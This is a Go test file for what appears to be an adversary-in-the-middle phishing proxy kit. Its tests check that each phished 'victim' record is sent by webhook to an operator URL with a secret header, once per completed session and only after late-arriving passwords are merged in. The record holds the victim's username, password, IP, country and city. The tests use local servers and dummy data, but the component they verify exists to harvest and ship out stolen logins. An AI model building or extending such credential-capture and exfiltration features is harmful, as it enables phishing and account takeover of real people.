package proxy

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"sync"
	"testing"
	"time"
)

func TestWebhookPostsPayload(t *testing.T) {
	var (
		mu   sync.Mutex
		got  webhookPayload
		hdr  http.Header
		path string
	)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		path = r.URL.Path
		hdr = r.Header.Clone()
		json.NewDecoder(r.Body).Decode(&got)
		w.WriteHeader(http.StatusOK)
	}))
	defer srv.Close()

	n := NewWebhookNotifier(WebhookConfig{
		URL:     srv.URL + "/hook",
		Secret:  "s3cret",
		Headers: map[string]string{"X-Custom": "yes"},
	})
	n.Send(&Victim{
		ID: "v1", Username: "a@b.test", Password: "pw", IP: "1.2.3.4:5555",
		Country: "NL", City: "Ams", Phishlet: "t", Custom: map[string]string{"k": "v"},
	})

	mu.Lock()
	defer mu.Unlock()
	if path != "/hook" {
		t.Fatalf("path %q", path)
	}
	if hdr.Get("X-Ravager-Secret") != "s3cret" || hdr.Get("X-Custom") != "yes" {
		t.Fatalf("headers missing: %v", hdr)
	}
	if got.Event != "capture" || got.Username != "a@b.test" || got.IP != "1.2.3.4" {
		t.Fatalf("payload wrong: %+v", got)
	}
	if got.Custom["k"] != "v" {
		t.Fatalf("custom missing: %+v", got.Custom)
	}
}

func TestWebhookNilIsNoop(t *testing.T) {
	var n *WebhookNotifier
	n.Send(&Victim{ID: "v1"})
	if !n.LastFired().IsZero() {
		t.Fatal("nil notifier should report zero time")
	}
	if n.String() != "disabled" {
		t.Fatalf("got %q", n.String())
	}
}

func TestWebhookFiresOncePerEpoch(t *testing.T) {
	var (
		mu    sync.Mutex
		count int
	)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		count++
		mu.Unlock()
	}))
	defer srv.Close()

	store := NewDataStore("", nil)
	store.SetWebhook(NewWebhookNotifier(WebhookConfig{URL: srv.URL}))
	store.UpsertCredential("v1", "a@b.test", "pw", nil, "1.2.3.4", "ua", "/", "t")

	v := store.victimByID("v1")
	store.MarkComplete(v)
	store.MarkComplete(v)
	time.Sleep(webhookSettle + 700*time.Millisecond)

	mu.Lock()
	defer mu.Unlock()
	if count != 1 {
		t.Fatalf("want 1 webhook, got %d", count)
	}
}

// A completion that fires before the credentials arrive must not ship an empty
// payload: the settle window lets the credential merge land first.
func TestWebhookWaitsForCredentials(t *testing.T) {
	var (
		mu   sync.Mutex
		got  webhookPayload
		seen bool
	)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		seen = true
		json.NewDecoder(r.Body).Decode(&got)
	}))
	defer srv.Close()

	store := NewDataStore("", nil)
	store.SetWebhook(NewWebhookNotifier(WebhookConfig{URL: srv.URL}))
	store.UpsertCredential("v1", "", "", nil, "1.2.3.4", "ua", "/", "t")

	store.MarkComplete(store.victimByID("v1"))
	time.Sleep(webhookSettle / 3)
	store.UpsertCredential("v1", "late@x.test", "pw", nil, "1.2.3.4", "ua", "/", "t")

	time.Sleep(webhookSettle + 700*time.Millisecond)

	mu.Lock()
	defer mu.Unlock()
	if !seen {
		t.Fatal("webhook never fired")
	}
	if got.Username != "late@x.test" || got.Password != "pw" {
		t.Fatalf("payload should carry late credentials: %+v", got)
	}
}

func TestWebhookConfigValidation(t *testing.T) {
	cases := []struct{ name, body string }{
		{"relative url", `"webhook":{"url":"/hook"}`},
		{"bad scheme", `"webhook":{"url":"ftp://x.test/h"}`},
		{"bad method", `"webhook":{"url":"https://x.test/h","method":"DELETE"}`},
	}
	for _, c := range cases {
		cm := NewConfigManager()
		err := cm.loadFromBytes([]byte(`{"name":"t","phish_domain":"t.local",` + baseHosts + `,` + c.body + `}`))
		if err == nil {
			t.Fatalf("%s: expected error", c.name)
		}
	}
}
